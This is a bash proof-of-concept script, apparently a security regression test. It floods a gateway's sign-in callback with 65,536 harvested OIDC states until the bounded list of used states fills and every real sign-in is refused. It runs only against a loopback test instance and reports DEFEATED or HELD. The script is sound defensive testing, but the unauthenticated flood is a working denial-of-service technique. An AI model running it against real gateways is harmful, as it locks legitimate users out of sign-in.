#!/usr/bin/env bash
# Level 2 attack: an unauthenticated flood fills the gateway's one list of used sign-in
# states, so every sign-in on every route of that gateway is refused for ten minutes.
#
# Seen at commit b9fde8d. The gateway keeps one bounded map of the sign-in states its
# callback has accepted (usedStates, internal/agent/gateway/signin.go), capped at usedMax
# = 65536 across the whole process. A page load at any signed-in route returns a 302 whose
# Location carries a freshly sealed state; the callback records that state as used before it
# looks for a code. No sign-in, no cookie and no credential is needed. Harvest 65536 states
# from the 302s, spend them all at the callback, and add() returns full: the callback answers
# 503 "the list of used states is full" and so does every real sign-in until the states age
# out (startFor = 10 minutes). The flood is unauthenticated and repeatable.
#
# This brings up the gateway alone on loopback through its test hook (NEXTGEN_TEST_HOOKS=1),
# exactly as scripts/home-sign-in.sh MODE=hook does. No machine names, addresses or domains
# from any real environment appear here; the hosts are documentation names under .example.test
# and everything binds to 127.0.0.1.
#
#   level2-signin-dos.sh PATH_TO_NEXTGEN   [N]     N: states to spend (default 65536)
#
# Prints DEFEATED or HELD. Needs Linux or macOS, bash, curl, openssl, awk.
set -u
BIN=${1:?usage: level2-signin-dos.sh PATH_TO_NEXTGEN [N]}
N=${2:-65536}

ZONE=trial.example.test
R1=web.$ZONE PUB=pub.$ZONE S=sign-in.$ZONE
IDH=id.example.test
GWS=28443 GWP=28080 PP=29443 A1=29081 A3=29083
ISSUER=https://$IDH:$PP CLIENT=nextgen-trial SECRET='bed-secret-value'
W=$(mktemp -d "${TMPDIR:-/tmp}/level2-dos.XXXXXX"); PIDS=""
cleanup() { for p in $PIDS; do kill "$p" 2>/dev/null; done; rm -rf "$W"; }
trap cleanup EXIT

CT=(); for h in $R1 $PUB $S; do CT+=(--connect-to "$h:443:127.0.0.1:$GWS"); done
CT+=(--connect-to "$IDH:$PP:127.0.0.1:$PP")
cu() { curl -sS --max-time 300 --cacert "$W/roots.pem" "${CT[@]}" "$@"; }
jstr() { awk 'BEGIN{ORS=""} {gsub(/\\/,"\\\\"); gsub(/"/,"\\\""); print $0 "\\n"}' "$1"; }
uuid() { cat /proc/sys/kernel/random/uuid 2>/dev/null || uuidgen | tr 'A-F' 'a-f'; }
key() { head -c 32 /dev/urandom | base64 | tr -d '\n'; }
route() { printf '{"name":"%s","host":"%s","who":"%s","id":"%s","backends":[{"addr":"127.0.0.1:%s","ready":true}]}' "$@"; }

openssl ecparam -name prime256v1 -genkey -noout -out "$W/ca.key" 2>/dev/null
openssl req -x509 -new -key "$W/ca.key" -subj "/CN=level2 test root" -days 2 -out "$W/ca.pem" 2>/dev/null
openssl ecparam -name prime256v1 -genkey -noout -out "$W/gw.key" 2>/dev/null
openssl req -new -key "$W/gw.key" -subj "/CN=*.$ZONE" -out "$W/gw.csr" 2>/dev/null
printf 'subjectAltName=DNS:*.%s\n' "$ZONE" >"$W/gw.ext"
openssl x509 -req -in "$W/gw.csr" -CA "$W/ca.pem" -CAkey "$W/ca.key" -CAcreateserial -days 2 -extfile "$W/gw.ext" -out "$W/gw.pem" 2>/dev/null
printf '%s' "$SECRET" >"$W/client-secret"
"$BIN" debug oidc-provider --listen 127.0.0.1:$PP --issuer "$ISSUER" --client-id "$CLIENT" \
	--client-secret-file "$W/client-secret" --redirect-uri "https://$S/.nextgen/sign-in/callback" \
	--ca-out "$W/provider-root.pem" >"$W/provider.log" 2>&1 &
PIDS="$PIDS $!"
"$BIN" debug oidc-echo --listen 127.0.0.1:$A1 --name web >"$W/app1.log" 2>&1 & PIDS="$PIDS $!"
"$BIN" debug oidc-echo --listen 127.0.0.1:$A3 --name pub >"$W/app3.log" 2>&1 & PIDS="$PIDS $!"
for i in $(seq 50); do [ -s "$W/provider-root.pem" ] && break; sleep 0.1; done
cat "$W/ca.pem" "$W/provider-root.pem" >"$W/roots.pem"
for i in $(seq 50); do cu -o "$W/jwks.json" "$ISSUER/keys" 2>/dev/null && break; sleep 0.1; done
K1=$(key); R1_ID=$(uuid)
si=$(printf '{"gateway":"home","host":"%s","provider":"test","issuer":"%s","client_id":"%s","client_secret":"%s","token_auth":"basic","authorization_endpoint":"%s","token_endpoint":"%s","end_session_endpoint":"%s","scopes":["openid"],"algs":["ES384","RS256"],"jwks":"%s","ca_pem":"%s","name_claim":"sub","signed_in_for_ms":43200000,"keys":[{"id":"1","key":"%s"}],"token_addrs":["127.0.0.1"]}' \
	"$S" "$ISSUER" "$CLIENT" "$SECRET" "$ISSUER/authorize" "$ISSUER/token" "$ISSUER/end-session" "$(jstr "$W/jwks.json")" "$(jstr "$W/provider-root.pem")" "$K1")
printf '{"gateways":[{"name":"home","address":"127.0.0.1","routes":[%s],"signed_in_routes":[%s]}],"certs":[{"names":["*.%s"],"cert_pem":"%s","key_pem":"%s"}],"sign_ins":[%s]}\n' \
	"$(route pub "$PUB" public "" $A3)" "$(route web "$R1" signed-in "$R1_ID" $A1)" "$ZONE" "$(jstr "$W/gw.pem")" "$(jstr "$W/gw.key")" "$si" >"$W/snap.json"
NEXTGEN_TEST_HOOKS=1 "$BIN" gateway --test-snapshot "$W/snap.json" --test-https $GWS --test-http $GWP >>"$W/gw.log" 2>&1 &
PIDS="$PIDS $!"
for i in $(seq 50); do cu -o /dev/null "https://$PUB/" 2>/dev/null && break; sleep 0.1; done

loc() { tr -d '\r' <"$W/h" | awk 'tolower($1)=="location:"{print $2}' | tail -1; }
signin() { # signin JAR: the four hops, leaves a sign-in cookie in JAR; echoes the last code reached
	local jar=$1 a c d last
	last=$(cu -o /dev/null -D "$W/h" -w '%{http_code}' -b "$jar" -c "$jar" -H 'Accept: text/html' "https://$R1/"); a=$(loc)
	[ -n "$a" ] && { last=$(cu -o /dev/null -D "$W/h" -w '%{http_code}' "$a"); c=$(loc); }
	[ -n "${c:-}" ] && { last=$(cu -o /dev/null -D "$W/h" -w '%{http_code}' "$c"); d=$(loc); }
	[ -n "${d:-}" ] && last=$(cu -o /dev/null -D "$W/h" -w '%{http_code}' -b "$jar" -c "$jar" "$d")
	echo "$last"
}

: >"$W/jar0"
[ "$(signin "$W/jar0")" = 303 ] || { echo "a sign-in did not complete before the attack; cannot test"; exit 2; }

# Harvest N sealed states from the 302s (no sign-in), then spend them all at the callback.
awk -v n="$N" -v u="https://$R1/" 'BEGIN{for(i=0;i<n;i++) print "url = \"" u "\""}' >"$W/starts.cfg"
cu -H 'Accept: text/html' --parallel --parallel-max 64 -w '%{redirect_url}\n' -K "$W/starts.cfg" 2>/dev/null |
	sed -n 's/.*[?&]state=\([^&]*\).*/\1/p' >"$W/states"
awk -v u="https://$S/.nextgen/sign-in/callback?state=" '{print "url = \"" u $0 "\""}' "$W/states" >"$W/cbs.cfg"
cu --parallel --parallel-max 64 -o /dev/null -K "$W/cbs.cfg" 2>/dev/null

code=$(signin "$W/jar1")
full=$(grep -c 'used states is full' "$W/gw.log")
echo "states harvested with no sign-in: $(wc -l <"$W/states" | tr -d ' '); a real sign-in now answers: $code; 'full' log lines: $full"
if [ "$code" != 303 ] && [ "$full" -gt 0 ]; then
	echo "DEFEATED: an unauthenticated flood fills the gateway's one list of used states; every sign-in is refused until the states expire (10 minutes)"
else
	echo "HELD: a sign-in still completes after the flood"
fi
